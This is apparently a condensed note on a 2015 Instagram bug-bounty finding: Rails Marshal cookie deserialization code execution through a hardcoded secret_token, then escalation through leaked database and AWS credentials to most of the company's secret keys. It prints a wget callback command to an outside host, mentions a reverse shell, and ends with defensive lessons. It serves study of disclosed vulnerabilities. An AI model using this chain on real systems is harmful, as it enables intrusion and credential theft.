# Instagram's Million Dollar Bug - Wesley Wineberg (2015)
Source: http://exfiltrated.com/research-Instagram-RCE.php (via web.archive.org 2015-12-17)
Scraped: 2026-11-29 | Ruby on Rails Marshal cookie deserialization RCE

## Target type
sensu.instagram.com - a public Sensu monitoring admin panel built on the open-source "Sensu-Admin" Rails app.

## Recon signal / root cause
The open-source Sensu-Admin repo (github sensu/sensu-admin) had a HARDCODED Ruby `secret_token` in `config/initializers/secret_token.rb`. Instagram left it unchanged in production. In Rails <= 3.x, session cookies are HMAC-SIGNED-then-Marshal-deserialized: knowing secret_token lets you FORGE a validly-signed cookie, and Rails deserializes the cookie via `Marshal.load` -> code execution (CVE-2013-3221 class; Phrack "Attacking Ruby on Rails", charliesome rails-3.2.10-RCE gadget).

## Exploitation (Rails Marshal cookie RCE)
1. Build a malicious serialized object locally using the documented Rails 3.2.10 gadget (an `ERB`/`ActiveSupport::Deprecation::DeprecatedInstanceVariableProxy` chain that evaluates embedded Ruby). Confirm `Marshal.load` runs the embedded command locally.
2. Sign the serialized payload with the leaked secret_token, combine signature+payload into a `_sensu-admin_session` cookie (base64 object `--` HMAC).
3. Send it; server verifies the signature (valid key), Marshal.load's the object -> runs `eval('system("wget http://exfiltrated.com/test-instagram")')`. Confirmed callback -> upgraded to a reverse shell.

## Escalation (chain, real-world lesson)
RCE -> read /etc/sensu/config.json -> Postgres creds (dumped ~60 employee accounts, bcrypt but 12 cracked instantly: "changeme" x6, username x3, "password" x2, "instagram"); and an AWS keypair. AWS key -> S3 bucket with a SECOND AWS key (versioned tarball of an old autoscale-kitchen revision with a Vagrant config) -> read ALL 82 S3 buckets: Instagram source code, SSL private keys (*.instagram.com), auth-cookie signing keys, OAuth/API keys (Twitter/FB/Flickr/Tumblr/Foursquare), iOS/Android signing keys, email creds. Essentially all of Instagram's secret key material. (Famous also for the disclosure-drama aftermath with Facebook.)

## Lesson / pattern
A LEAKED SIGNING KEY turns a signed-serialized cookie from safe into trivial RCE - the HMAC only proves provenance, not safety; once the key leaks (hardcoded in open-source, committed to git, default/weak), any attacker forges a valid signed Marshal/ViewState/JWT payload and reaches the deserialization sink. ALWAYS check: is the framework's secret (Rails secret_key_base/secret_token, ASP.NET machineKey, Django SECRET_KEY) hardcoded in an open-source base image or a public repo? Rails signed cookies pre-5.0 used Marshal (RCE); 4.1+ moved toward JSON. Defense-in-depth failure: one server RCE -> whole-company key compromise (no network segregation, AWS key chaining, secrets strewn across old S3 versions).
